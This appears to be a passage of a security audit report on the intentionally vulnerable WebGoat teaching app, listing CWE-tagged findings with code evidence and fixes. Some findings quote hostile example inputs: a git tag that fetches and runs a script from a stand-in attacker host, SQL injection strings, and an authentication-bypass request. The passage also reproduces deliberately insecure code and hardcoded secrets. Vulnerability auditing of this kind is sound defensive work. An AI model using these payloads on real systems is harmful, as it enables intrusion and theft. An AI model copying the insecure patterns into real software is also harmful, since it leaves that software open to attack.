
## .github/workflows/build.yml

### [MEDIUM] Workflow does not restrict `GITHUB_TOKEN` permissions
- **File**: `.github/workflows/build.yml:1`
- **CWE**: CWE-732
- **Evidence**:
```yaml
name: "Main / Pull requests build"
on:
    pull_request:
        paths-ignore:
            - '.txt'
            - 'LICENSE'
            - 'docs/**'
        branches: [ main ]
    push:
        branches:
            - main
```
- **Explanation**: The workflow declares no `permissions:` block, so it inherits the repository/organization default `GITHUB_TOKEN` permission set, which in many organizations is read/write for all scopes (or, at minimum, write on `contents`). The job runs on `pull_request` events, including pull requests opened from forks, and executes repository-controlled code (`mvn verify`, pre-commit hooks, and the local composite action `./.github/actions/java-setup`, whose content is taken from the PR head). Any malicious or compromised build script, Maven plugin, or pre-commit hook in the PR can use the ambient `GITHUB_TOKEN` to push commits, create releases, or modify repository settings. Declaring an explicit least-privilege block (e.g. `permissions: contents: read`) removes this escalation path.

### [LOW] Third-party actions referenced by mutable tags instead of pinned commit SHAs
- **File**: `.github/workflows/build.yml:19`
- **CWE**: CWE-829
- **Evidence**:
```yaml
              -   name: Checkout git repository
                  uses: actions/checkout@v7
              -   name: Setup python
                  uses: actions/setup-python@v7
...
              -   name: Pre-commit checks
                  uses: pre-commit/action@v3.0.1
              -   name: pre-commit-c-lite
                  uses: pre-commit-ci/lite-action@v1.2.0
```
- **Explanation**: All external actions are referenced by floating version tags (`@v7`, `@v3.0.1`, `@v1.2.0`) rather than immutable commit SHAs. Tags in the upstream action repositories can be re-pointed at a new commit by the upstream owner (or by anyone who compromises that account), so the exact code executed in this privileged CI context is not fixed at review time. This is the standard supply-chain weakness for GitHub Actions and is mitigated by pinning to full commit SHAs.

## .github/workflows/release.yml

### [HIGH] Script injection via unsanitized tag name interpolated into shell commands
- **File**: `.github/workflows/release.yml:25`
- **CWE**: CWE-78
- **Evidence**:
```
        - name: "Set labels for ${{ github.ref }}"
          run: |
            echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
            WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
            echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
        - name: Build with Maven
          run: |
            mvn --no-transfer-progress versions:set -DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}
```
- **Explanation**: The workflow is triggered by `push` on tags matching `v*`, and `github.ref_name` is the attacker-influenced tag name. Git ref names permit characters such as `$`, `(`, `)`, `;`, `|`, and backticks (only spaces, `~`, `^`, `:`, `?`, `*`, `[`, `\` and control chars are forbidden). A tag such as `v1.0$(curl attacker/x|sh)` or `v1.0;id` is therefore a valid ref and is substituted verbatim into the `run:` script by the Actions expression evaluator, before the shell parses it. The result is arbitrary command execution in the runner with `contents: write` and access to `secrets.GITHUB_TOKEN` and the Docker Hub credentials, allowing repository tampering, secret exfiltration, and malicious image publication. The same tainted value is re-injected at line 30 through `env.WEBGOAT_MAVEN_VERSION` (values written to `$GITHUB_ENV` are re-substituted into later `run` blocks), and it also flows into the Docker tag/build-arg values (lines 68–71, 81–84), enabling poisoned image tags. Fix: never interpolate untrusted ref data directly into shell; pass it through `env:` and quote it (`"$WEBGOAT_TAG_VERSION"`), and validate it against a strict regex such as `^v[0-9]+\.[0-9]+(\.[0-9]+)?$` before use.

### [MEDIUM] Third-party actions pinned to mutable tags instead of commit SHAs
- **File**: `.github/workflows/release.yml:16`
- **CWE**: CWE-829
- **Evidence**:
```
        - uses: actions/checkout@v7
...
        - uses: softprops/action-gh-release@v3
...
        - uses: docker/setup-qemu-action@v4.2.0
...
        - uses: docker/setup-buildx-action@v4
...
        - uses: docker/login-action@v4.7.0
...
        - uses: docker/build-push-action@v7.3.0
...
        - uses: devops-infra/action-commit-push@v1.5.0
...
        - uses: devops-infra/action-pull-request@v1.4.0
```
- **Explanation**: All actions are referenced by mutable version tags (or, for `actions/checkout@v7`, a floating major tag) rather than immutable commit SHAs. A compromised or hijacked upstream repository/tag can push a malicious release under the same tag, which is then executed with `contents: write`, `pull-requests: write`, and access to `DOCKERHUB_TOKEN`/`GITHUB_TOKEN` — enabling supply-chain code execution and credential/image tampering. Pin every action to a full commit SHA and update via Dependabot.

## Dockerfile

_No vulnerabilities found._

## pom.xml

### [HIGH] Use of vulnerable XStream 1.4.5 (deserialization RCE)
- **File**: `pom.xml:112`
- **CWE**: CWE-502 (Deserialization of Untrusted Data) / CWE-1104 (Use of Unmaintained Third Party Components)
- **Evidence**:
```
    <xstream.version>1.4.5</xstream.version>
...
        <dependency>
          <groupId>com.thoughtworks.xstream</groupId>
          <artifactId>xstream</artifactId>
          <version>${xstream.version}</version>
        </dependency>
```
- **Explanation**: XStream 1.4.5 is affected by multiple known deserialization RCE vulnerabilities (CVE-2021-21351, CVE-2021-21349, CVE-2021-39139, CVE-2021-39144, CVE-2021-41830). Any endpoint that deserializes attacker-controlled XML with this XStream instance (e.g. via `XStream.fromXML` on request bodies) can be abused to instantiate arbitrary gadget classes (e.g. `java.lang.ProcessBuilder`/`EventHandler` chains) and achieve remote code execution on the server. The library is shipped as a compile/runtime dependency of the application, so the vulnerable code path is present in the deployed artifact. Even if the lesson intentionally demonstrates insecure deserialization, the vulnerable library version should be pinned to a patched release (1.4.21+) or the deserialization allow-list must be enforced.

### [MEDIUM] Outdated jjwt 0.9.1 JWT library
- **File**: `pom.xml:80`
- **CWE**: CWE-1104 (Use of Unmaintained Third Party Components)
- **Evidence**:
```
    <jjwt.version>0.9.1</jjwt.version>
...
        <dependency>
          <groupId>io.jsonwebtoken</groupId>
          <artifactId>jjwt</artifactId>
          <version>${jjwt.version}</version>
        </dependency>
```
- **Explanation**: The 0.9.x line of `io.jsonwebtoken:jjwt` was last released in 2018 and is unmaintained; it predates the hardening added in 0.10.x/0.11.x/0.12.x (explicit algorithm/key-type enforcement, `SecretKey`/`KeyPair` validation, removal of the legacy `signWith(SignatureAlgorithm, String)` base64-secret API that silently accepts weak keys). Using it in JWT creation/verification code risks algorithm-confusion and weak-key acceptance, allowing token forgery or signature bypass in the JWT-based lessons/endpoints.

### [MEDIUM] Vulnerable commons-lang3 3.14.0 (DoS via ClassUtils.getClass)
- **File**: `pom.xml:74`
- **CWE**: CWE-400 (Uncontrolled Resource Consumption) / CWE-1104
- **Evidence**:
```
    <commons-lang3.version>3.14.0</commons-lang3.version>
...
        <dependency>
          <groupId>org.apache.commons</groupId>
          <artifactId>commons-lang3</artifactId>
        </dependency>
```
- **Explanation**: Apache Commons Lang 3.14.0 is affected by CVE-2025-48924: `ClassUtils.getClass()` performs unbounded recursion/looping on crafted long class-name strings, allowing an attacker who can influence a class name passed to `ClassUtils.getClass()` (e.g. via deserialization or dynamic class lookup) to cause a StackOverflowError / denial of service. The fix landed in 3.18.0; the pinned 3.14.0 remains vulnerable.

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [CRITICAL] Insecure deserialization triggers command execution in readObject
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:46`
- **CWE**: CWE-502
- **Evidence**:
```java
private void readObject(ObjectInputStream stream) throws Exception {
  // unserialize data so taskName and taskAction are available
  stream.defaultReadObject();
  ...
  if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
      && taskAction.length() < 22) {
    log.info("about to execute: {}", taskAction);
    try {
      Process p = Runtime.getRuntime().exec(taskAction);
```
- **Explanation**: The class implements a custom `readObject` that deserializes attacker-controlled fields and then executes `taskAction` as an OS command. Any endpoint or flow that deserializes untrusted data (e.g. a task queue, session store, or request body containing a serialized `VulnerableTaskHolder`) allows an attacker to supply a crafted `taskAction` and have the server spawn a process during deserialization — remote code execution. The `startsWith("sleep"/"ping")` filter is a weak, bypassable guard (e.g. `ping` with arguments, or any other prefix-matching utility), and there is no allow-list of permitted commands, no `ObjectInputFilter`, and no type validation before `defaultReadObject()`.

### [HIGH] OS command injection via attacker-controlled taskAction
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:67`
- **CWE**: CWE-78
- **Evidence**:
```java
Process p = Runtime.getRuntime().exec(taskAction);
BufferedReader in = new BufferedReader(new InputStreamReader(p.getInputStream()));
String line = null;
while ((line = in.readLine()) != null) {
  log.info(line);
}
```
- **Explanation**: `taskAction` comes straight from the deserialized stream and is passed to `Runtime.exec(String)`, which tokenizes the string on whitespace and executes the first token as a program with the rest as arguments. The only validation is a prefix check and a 22-character length limit, so an attacker can run arbitrary binaries available on the server (e.g. `ping` with flags that write/exfiltrate data, or any other executable whose name begins with the allowed prefixes), and the command output is echoed into the application log, enabling data exfiltration. Combined with the deserialization flaw above, this yields unauthenticated remote command execution.

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [HIGH] CSRF protection disabled globally
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352
- **Evidence**:
```java
.csrf(csrf -> csrf.disable())
```
- **Explanation**: Disabling Spring Security's CSRF token check removes the only built-in defense against cross-site request forgery. Any state-changing endpoint (e.g. `/service/admin/**`, lesson endpoints, profile/password changes) can be triggered by a malicious site the victim visits while authenticated, since the browser attaches the session cookie automatically. Combined with `formLogin` session-cookie authentication, an attacker can perform actions as the victim, including administrative actions if the victim is an admin.

### [HIGH] Plaintext password storage (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:96-99`
- **CWE**: CWE-256 / CWE-916
- **Evidence**:
```java
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: `NoOpPasswordEncoder` compares passwords as plaintext, so passwords are stored and compared without hashing. Any database dump, backup, log, or SQL-injection read exposes every user's credentials in cleartext, enabling credential reuse attacks against other systems. A bcrypt/argon2 encoder should be used.

### [MEDIUM] Security response headers disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693
- **Evidence**:
```java
.headers(headers -> headers.disable())
```
- **Explanation**: Disabling the default headers removes `X-Frame-Options`/`frame-ancestors`, `X-Content-Type-Options`, `Cache-Control` and HSTS. The application can be framed (clickjacking) and MIME-sniffed, and the missing HSTS allows SSL-stripping downgrade attacks.

### [MEDIUM] Unauthenticated access to Spring Boot Actuator endpoints
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45`
- **CWE**: CWE-306
- **Evidence**:
```java
"/actuator/**")
    .permitAll()
```
- **Explanation**: All actuator endpoints are exposed without authentication. Depending on enabled exposure this leaks environment variables, configuration properties (potentially secrets), heap dumps, thread dumps, and metrics, and may expose `/actuator/env` write access or `/actuator/heapdump` for information disclosure and DoS.

### [MEDIUM] Unauthenticated mail-receiving endpoint (mail injection / spam relay)
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:50-51`
- **CWE**: CWE-306
- **Evidence**:
```java
.requestMatchers(HttpMethod.POST, "/mail")
    .permitAll()
```
- **Explanation**: Any anonymous internet client can POST to `/mail` and deliver arbitrary mail into the application's mailbox, enabling mail injection/spam and storage exhaustion (DoS) without any authentication or rate limiting. The endpoint should require authentication or at least validate/limit the sender.

### [LOW] Logout does not clear the session cookie / no explicit CSRF on logout
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:70`
- **CWE**: CWE-613
- **Evidence**:
```java
.logout(logout -> logout.deleteCookies("JSESSIONID").invalidateHttpSession(true))
```
- **Explanation**: With CSRF disabled, an attacker can force-logout a victim via a cross-site GET/POST to the logout URL (logout CSRF), and the session cookie is only deleted by name, so any additional session-tracking cookies remain valid.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [HIGH] Missing authorization check allows any user to delete the entire mailbox of all users
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67`
- **CWE**: CWE-862 (Missing Authorization)
- **Evidence**:
```java
  @DeleteMapping("/mail")
  @ResponseStatus(HttpStatus.ACCEPTED)
  public void deleteAllMail() {
    mailboxRepository.deleteAll();
  }
```
- **Explanation**: The endpoint performs a global `deleteAll()` on the repository with no ownership/authorization check and no scoping to the authenticated principal (unlike the read endpoints, which filter by `authentication.getName()`). Any authenticated user (and, depending on the security filter chain, potentially an unauthenticated request) can issue `DELETE /mail` and wipe every user's mailbox, including lesson-critical emails sent by WebWolf (e.g. the XSS/SSRF lessons that deliver a link by mail). This is a denial-of-service / integrity issue that also destroys evidence of other users' activity. The delete should be scoped to the caller's own messages (e.g. `deleteAllByRecipient(username)`) and restricted to an administrative role.

### [MEDIUM] Unrestricted mail submission permits spoofing and arbitrary-recipient mail injection
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58`
- **CWE**: CWE-284 (Improper Access Control) / CWE-345 (Insufficient Verification of Data Authenticity)
- **Evidence**:
```java
  @PostMapping("/mail")
  @ResponseStatus(HttpStatus.CREATED)
  public void sendEmail(@RequestBody Email email) {
    email.setTime(LocalDateTime.now());
    mailboxRepository.save(email);
  }
```
- **Explanation**: The request body is bound directly to the persisted `Email` entity, so the client fully controls `recipient`, `from`, `subject` and `content`. There is no check that the sender matches the authenticated user, nor any restriction on the recipient. Any user can therefore forge mail appearing to come from another user or from an internal/trusted address, and can deliver arbitrary content (including HTML/JS payloads) into another user's mailbox, which is later rendered by the `mailbox` view. This enables phishing of other users and, if the mailbox template renders message bodies as HTML, stored XSS in the victim's mailbox view. The endpoint should derive the sender from the `Authentication` principal and validate the recipient against an allow-list.

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [HIGH] SQL Injection via username in dynamic `CREATE SCHEMA` statement
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```java
  private void createLessonsForUser(WebGoatUser webGoatUser) {
    jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
    flywayLessons.apply(webGoatUser.getUsername()).migrate();
  }
```
- **Explanation**: The username is concatenated directly into a SQL statement executed through `JdbcTemplate`. The only "escaping" is a pair of double quotes, which an attacker can break out of by supplying a username containing `"` (e.g. `x" ; DROP TABLE users; --` or `x" ; CREATE TABLE evil(...) ; --`). Since `addUser()` is reachable from user registration (self-service signup), an unauthenticated attacker controls the injected string, allowing arbitrary SQL execution against the database (data exfiltration, modification, or denial of service), and also arbitrary schema creation. The value must be bound as a parameter or the identifier strictly validated/escaped (e.g. allow-list of `[A-Za-z0-9_.-]` and quote doubling).

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [HIGH] Authentication bypass: security-question verification ignores the userId and accepts arbitrary answer keys
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:57`
- **CWE**: CWE-287 (Improper Authentication) / CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```java
  public boolean verifyAccount(Integer userId, HashMap<String, String> submittedQuestions) {
    // short circuit if no questions are submitted
    if (submittedQuestions.entrySet().size() != secQuestionStore.get(verifyUserId).size()) {
      return false;
    }

    if (submittedQuestions.containsKey("secQuestion0")
        && !submittedQuestions
            .get("secQuestion0")
            .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
      return false;
    }

    if (submittedQuestions.containsKey("secQuestion1")
        && !submittedQuestions
            .get("secQuestion1")
            .equals(secQuestionStore.get(verifyUserId).get("secQuestion1"))) {
      return false;
    }

    // else
    return true;
  }
```
- **Explanation**: Two flaws combine into a full account-verification bypass. (1) The `userId` parameter is never used — every lookup is against the hard-coded `verifyUserId` (1223445) store, so the check is not bound to the account being verified (CWE-639). (2) The answer checks are guarded by `containsKey(...)`: if the submitted map does not contain `secQuestion0`/`secQuestion1`, the corresponding `if` block is skipped entirely and no comparison is ever performed. The only real constraint is that the map has exactly 2 entries. An attacker therefore submits any two arbitrary keys with arbitrary/empty values (e.g. `{"a":"x","b":"y"}`), the size check passes, both `containsKey` guards are false, and the method returns `true` — verifying the account without knowing any security question answer. This allows unauthorized account takeover of the target user.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [HIGH] SQL Injection via string concatenation in login query
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:43-49`
- **CWE**: CWE-89
- **Evidence**:
```java
PreparedStatement statement =
    connection.prepareStatement(
        "select password from challenge_users where userid = '"
            + username_login
            + "' and password = '"
            + password_login
            + "'");
```
- **Explanation**: The query is built by concatenating raw user input into a SQL string; `PreparedStatement` is used only as a statement wrapper, not with bound parameters, so it provides no protection. Although `username_login` is constrained to the literal `Larry`, `password_login` is fully attacker-controlled and unescaped. A request such as `username_login=Larry&password_login=' or '1'='1` (or a UNION-based payload) alters the query logic, allowing authentication bypass and retrieval of arbitrary data from the database (e.g., other users' passwords) via UNION SELECT. The fix is to use real parameter binding: `connection.prepareStatement("select password from challenge_users where userid = ? and password = ?")` with `statement.setString(1, username_login)` and `statement.setString(2, password_login)`.

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java

### [MEDIUM] RSA public exponent randomly chosen from small Fermat primes (e = 3, 5, 17)
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:29-46`
- **CWE**: CWE-310 (Cryptographic Weakness) / CWE-326 (Inadequate Encryption Strength)
- **Evidence**:
```java
  private static final BigInteger[] FERMAT_PRIMES = {
    BigInteger.valueOf(3),
    BigInteger.valueOf(5),
    BigInteger.valueOf(17),
    BigInteger.valueOf(257),
    BigInteger.valueOf(65537)
  };

  public static KeyPair generateKeyPair()
      throws NoSuchAlgorithmException, InvalidAlgorithmParameterException {
    KeyPairGenerator keyPairGenerator = KeyPairGenerator.getInstance("RSA");
    RSAKeyGenParameterSpec kpgSpec =
        new RSAKeyGenParameterSpec(
            2048, FERMAT_PRIMES[new SecureRandom().nextInt(FERMAT_PRIMES.length)]);
```
- **Explanation**: The public exponent is randomly selected from a set that includes the tiny values 3, 5 and 17. With e = 3 (or 5), RSA becomes vulnerable to classic low-exponent attacks: for small/structured plaintexts (e.g. padded messages, low-entropy tokens, or when the ciphertext is directly exposed) an attacker can recover the plaintext by taking the integer cube root of the ciphertext, and Coppersmith-style lattice attacks become practical. Any key generated by this method with e = 3 or 5 is cryptographically weaker than the standard fixed e = 65537, and the weakness is non-deterministic (a key may be silently weak). The exponent should be fixed to 65537.

### [LOW] Signature value written to application logs at INFO level
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:74`
- **CWE**: CWE-532 (Insertion of Sensitive Information into Log File)
- **Evidence**:
```java
        log.info("signe the signature with result: {}", signature);
```
- **Explanation**: The raw signature (and, in the surrounding lesson flow, key material handled by this utility) is emitted to the log at INFO level, which is typically persisted in production log files and shipped to log aggregation systems. Anyone with log access can replay the signature to forge/validate messages, and log disclosure widens the attack surface for key material. Signature and key-related values should be logged only at DEBUG/TRACE or not at all.

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

### [MEDIUM] Use of broken MD5 hash algorithm for password hashing
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39-42`
- **CWE**: CWE-328
- **Evidence**:
```java
MessageDigest md = MessageDigest.getInstance("MD5");
md.update(secret.getBytes());
byte[] digest = md.digest();
md5Hash = DatatypeConverter.printHexBinary(digest).toUpperCase();
```
- **Explanation**: MD5 is cryptographically broken (practical collision and preimage attacks, e.g. chosen-prefix collisions) and must never be used to derive or store password/secret verifiers. Any system that relies on MD5 digests for authentication or integrity can be attacked with rainbow tables (the digest is unsalted, so identical secrets always produce identical hashes) or collision-based forgery. The same pattern is repeated in `getHash()` (line 84) where the algorithm is caller-supplied and MD5 is one of the offered options. A salted, iterated KDF (bcrypt/scrypt/Argon2/PBKDF2) or at minimum SHA-256 with a random salt should be used instead.

### [LOW] Non-cryptographic, predictable PRNG used to select secrets
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:37`
- **CWE**: CWE-330
- **Evidence**:
```java
String secret = SECRETS[new Random().nextInt(SECRETS.length)];
```
- **Explanation**: `java.util.Random` is a linear congruential generator whose output is fully predictable from a small number of observed values, and the secret space is only 5 hardcoded strings. An attacker who observes one or two generated hashes can reconstruct the PRNG state and predict the next selected secret, defeating the purpose of the challenge. `SecureRandom` should be used for any value that provides security value.

### [LOW] Hardcoded secret values embedded in source
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:28`
- **CWE**: CWE-798
- **Evidence**:
```java
public static final String[] SECRETS = {"secret", "admin", "password", "123456", "passw0rd"};
```
- **Explanation**: The set of accepted secrets is hardcoded in the source and consists of trivial dictionary values, including `password` and `123456`. Anyone with access to the artifact (or the public repository) knows the entire secret space, so the challenge provides no real authentication strength and the pattern encourages embedding credentials in code. Secrets should be generated at runtime and stored server-side only.

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java

### [HIGH] Insecure deserialization of untrusted user-supplied data
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:42-45`
- **CWE**: CWE-502
- **Evidence**:
```java
try (ObjectInputStream ois =
    new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
  before = System.currentTimeMillis();
  Object o = ois.readObject();
```
- **Explanation**: The `token` request parameter is Base64-decoded and passed directly to `ObjectInputStream.readObject()` with no class filtering (`ObjectInputFilter` / `resolveClass` allow-list) and no HMAC/signature verification of the payload. Any client can submit an arbitrary serialized object; if a gadget class (e.g. from commons-collections, Spring, or other libraries on the classpath) is reachable, `readObject()` triggers arbitrary code execution or other side effects (file writes, JNDI lookups, SSRF) on the server. The `instanceof VulnerableTaskHolder` check happens only *after* deserialization, so it provides no protection — the malicious gadget chain has already executed. The only "validation" is a timing check on the deserialization delay, which is trivially satisfiable and does not mitigate the RCE.

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

### [HIGH] Predictable / guessable session identifiers generated with non-cryptographic PRNG
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:25`
- **CWE**: CWE-330 (Use of Insufficiently Random Values) / CWE-338 (Use of Cryptographically Weak PRNG)
- **Evidence**:
```java
private static long id = new Random().nextLong() & Long.MAX_VALUE;
protected static final int MAX_SESSIONS = 50;

private static final DoublePredicate PROBABILITY_DOUBLE_PREDICATE = pr -> pr < 0.75;
private static final Supplier<String> GENERATE_SESSION_ID =
    () -> ++id + "-" + Instant.now().toEpochMilli();
```
- **Explanation**: The session/authentication token is built from a monotonically increasing counter (`++id`) concatenated with the current epoch millisecond timestamp. Both components are fully predictable to an attacker: the counter is sequential and the timestamp is public information (server response `Date` header, or brute-forced over a small window). The seed of `java.util.Random` is likewise derived from time and is not a CSPRNG, so the initial `id` value is also guessable. An attacker can therefore enumerate valid session IDs (e.g. `1-1700000000000`, `2-1700000000001`, ...) and present one to `authenticate()`, where `sessions.contains(authentication.getId())` matches and `authentication.setAuthenticated(true)` is executed — granting authenticated access to another user's session (session hijacking / broken authentication). Session identifiers must be generated with `SecureRandom` and at least 128 bits of entropy.

### [MEDIUM] Authentication granted solely on possession of a session ID, without credential verification
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:40`
- **CWE**: CWE-287 (Improper Authentication) / CWE-384 (Session Fixation)
- **Evidence**:
```java
if (StringUtils.isNotEmpty(authentication.getId())
    && sessions.contains(authentication.getId())) {
  authentication.setAuthenticated(true);
  return authentication;
}
```
- **Explanation**: The provider marks the `Authentication` as authenticated purely because the supplied ID matches a value in the in-memory session queue; no username/password, token signature, or other credential is validated. Combined with the predictable ID scheme above, any client that guesses or observes a valid ID is fully authenticated. Additionally, the queue is a plain `LinkedList` mutated from a `@ApplicationScope` singleton without synchronization, so concurrent requests can corrupt it or observe stale state (CWE-362), and the 50-entry FIFO eviction silently drops live sessions.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

### [HIGH] Insecure Direct Object Reference (IDOR) — no authorization check on target user profile
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:40-58`
- **CWE**: CWE-639
- **Evidence**:
```java
  @PutMapping(path = "/IDOR/profile/{userId}", consumes = "application/json")
  @ResponseBody
  public AttackResult completed(
      @PathVariable("userId") String userId, @RequestBody UserProfile userSubmittedProfile) {

    String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
    ...
    UserProfile currentUserProfile = new UserProfile(userId);
    if (userSubmittedProfile.getUserId() != null
        && !userSubmittedProfile.getUserId().equals(authUserId)) {
      currentUserProfile.setColor(userSubmittedProfile.getColor());
      currentUserProfile.setRole(userSubmittedProfile.getRole());
      userSessionData.setValue("idor-updated-other-profile", currentUserProfile);
```
- **Explanation**: The endpoint takes the target user id from the URL path and the profile attributes (including `role`) straight from the request body, and never verifies that the authenticated session user is permitted to modify that target. The only comparison performed is against the attacker-supplied `userSubmittedProfile.getUserId()`, which is itself client-controlled — an attacker simply sets the body `userId` to any value different from their own id (or omits it) and supplies an arbitrary `role`/`color`. This allows any authenticated user to modify another user's profile and to escalate their own role (e.g. `role > 1`), i.e. horizontal and vertical privilege escalation via IDOR. The code comments explicitly acknowledge the missing authorization check.

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

### [MEDIUM] Insecure Direct Object Reference — no horizontal access control on profile endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:43-59`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```java
public AttackResult completed(@PathVariable("userId") String userId) {
  ...
  String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
  if (userId != null && !userId.equals(authUserId)) {
    UserProfile requestedProfile = new UserProfile(userId);
    // secure code would ensure there was a horizontal access control check prior to dishing up
    // the requested profile
    if (requestedProfile.getUserId() != null
        && requestedProfile.getUserId().equals("2342388")) {
      return success(this)
          .feedback("idor.view.profile.success")
          .output(requestedProfile.profileToMap().toString())
          .build();
```
- **Explanation**: The endpoint accepts an arbitrary `userId` path parameter and loads/returns that user's profile without verifying that the authenticated session user is authorized to view it. The only check is that the requested id differs from the caller's own id, and the response is gated on a hardcoded target id (`2342388`), which is itself the exploit target. Any authenticated user (e.g. session value `idor-authenticated-as = tom`) can request `/IDOR/profile/<otherUserId>` and receive another user's profile data (PII from `profileToMap()`), i.e. horizontal privilege escalation / broken access control. Note this is the intentionally vulnerable WebGoat teaching lesson, but as written the code is exploitable in exactly the way the lesson demonstrates.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

### [HIGH] Hardcoded JWT signing key and user credentials in source code
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:45-46`
- **CWE**: CWE-798
- **Evidence**:
```java
public static final String PASSWORD = "bm5nahSkxCXZkKRy4";
private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
```
- **Explanation**: The HMAC-SHA512 signing key used to sign and verify all access tokens (`JWT_PASSWORD`) and the account password (`PASSWORD`) are embedded as literals in the source. Anyone with read access to the repository (or to the deployed artifact) can forge arbitrary JWTs — e.g. mint a token with `{"admin":"true","user":"Tom"}` — and bypass the authentication/authorization checks in `checkout()` and `newToken()`, or simply log in as Jerry. Hardcoded cryptographic keys also make key rotation impossible and allow offline brute-forcing of the short key space. Secrets should be loaded from a secret manager/environment configuration and the signing key should be a high-entropy random value.

### [MEDIUM] Refresh tokens stored in a shared, unsynchronized static list
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:47,76-77,131-132`
- **CWE**: CWE-362
- **Explanation**: `validRefreshTokens` is a plain `ArrayList` mutated concurrently by request threads (`add` in `createNewTokens`, `contains`/`remove` in `newToken`). Concurrent modification can corrupt the list's internal state, causing `ConcurrentModificationException` (denial of service) or lost/duplicated entries so that a refresh token is accepted more than once or a legitimate token is silently dropped. A concurrent set (e.g. `ConcurrentHashMap.newKeySet()`) should be used.

### [LOW] Refresh tokens generated with a non-cryptographic PRNG and stored in plaintext
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:76`
- **CWE**: CWE-330
- **Evidence**:
```java
String refreshToken = RandomStringUtils.randomAlphabetic(20);
```
- **Explanation**: `RandomStringUtils.randomAlphabetic` uses `java.util.Random`, a non-cryptographic PRNG whose output is predictable from observed values; refresh tokens are bearer credentials that grant new access tokens, so they should be generated with `SecureRandom` (or a UUID) and stored hashed rather than in plaintext in a static in-memory list.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

### [HIGH] Weak, predictable HMAC signing key derived from a tiny dictionary with non-cryptographic PRNG
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34-38`
- **CWE**: CWE-321 (Use of Hard-coded Cryptographic Key) / CWE-330 (Use of Insufficiently Random Values)
- **Evidence**:
```java
public static final String[] SECRETS = {
  "victory", "business", "available", "shipping", "washington"
};
public static final String JWT_SECRET =
    TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
